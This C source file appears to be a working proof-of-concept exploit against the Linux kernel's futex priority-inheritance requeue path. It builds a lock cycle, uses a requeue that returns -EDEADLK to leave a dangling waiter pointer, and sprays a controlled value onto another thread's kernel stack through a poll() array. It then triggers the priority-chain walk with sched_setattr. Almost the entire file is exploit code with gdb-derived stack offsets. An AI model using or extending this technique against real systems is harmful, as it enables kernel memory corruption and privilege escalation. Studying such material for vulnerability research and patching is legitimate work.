/* Stamp on the stack that pi_blocked_on actually points at.
 *
 * gdb showed (notes/DIRECT-OBSERVATION.md):
 *   orig_waiter   = ...3bf0 on stack A
 *   pi_blocked_on = ...7bf0 on stack B   (0x4000 = THREAD_SIZE higher)
 * i.e. the walk reads a waiter on a DIFFERENT thread's stack than the one that
 * called futex.  Every earlier attempt stamped T's own stack, so the payload
 * never landed where the walk looks.
 *
 * Here the OWNER thread -- whose stack is the "next one up" -- performs the
 * poll() carrier, so its 240-byte array lands in its own frame at +0x3b28,
 * which is the same region the dangling pointer addresses.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <linux/futex.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_o_tid, g_ostamped, g_inpoll;
static volatile int g_ready2;
static int g_pipe[2];
static uint64_t g_mark;

/* T: participates in the deadlock, then parks in userspace (no syscalls). */
static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);

    while (!g_ostamped)
        __asm__ __volatile__("yield" ::: "memory");
    return NULL;
}

/* OWNER: blocks on target then on inner (closes the cycle).  After the cycle is
 * built it issues the poll carrier itself, so the stamp lands on ITS stack. */
static void *thread_owner(void *p)
{
    (void)p;
    g_o_tid = (int)syscall(__NR_gettid);
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);

    /* wait until main has done the -EDEADLK requeue */
    while (!g_ready2)
        __asm__ __volatile__("yield" ::: "memory");

    struct pollfd fds[30];
    for (int i = 0; i < 30; i++) { fds[i].fd = -1; fds[i].events = 0; fds[i].revents = 0; }
    uint64_t *w = (uint64_t *)fds;
    w[25] = g_mark;
    w[26] = 0;
    w[27] = 0;
    w[28] = 0;
    w[29] = 0;
    fds[0].fd = g_pipe[0];
    fds[0].events = POLLIN;
    g_inpoll = 1;
    printf("[nb] owner stamping with poll, mark=%#llx\n", (unsigned long long)g_mark);
    fflush(stdout);
    poll(fds, 30, -1);
    return NULL;
}



int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    g_mark = (argc > 1) ? strtoull(argv[1], NULL, 0) : 0xdead0000dead0000ULL;
    if (pipe(g_pipe) != 0) return 1;

    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;

    pthread_t t, o;
    pthread_create(&o, NULL, thread_owner, NULL);
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    usleep(40000);

    long r = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[nb] requeue=%ld errno=%d (T tid=%d owner tid=%d)\n", r, errno, g_tid, g_o_tid);
    g_ready2 = 1;

    for (int i = 0; i < 800 && !g_inpoll; i++)
        usleep(5000);
    printf("[nb] owner in poll=%d\n", g_inpoll);
    fflush(stdout);

    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    errno = 0;
    long sr = syscall(__NR_sched_setattr, g_tid, &a, 0);
    printf("[nb] sched_setattr(T) -> %ld errno=%d\n", sr, errno);
    printf("[nb] RETURNED\n");
    fflush(stdout);
    g_ostamped = 1;
    return 0;
}
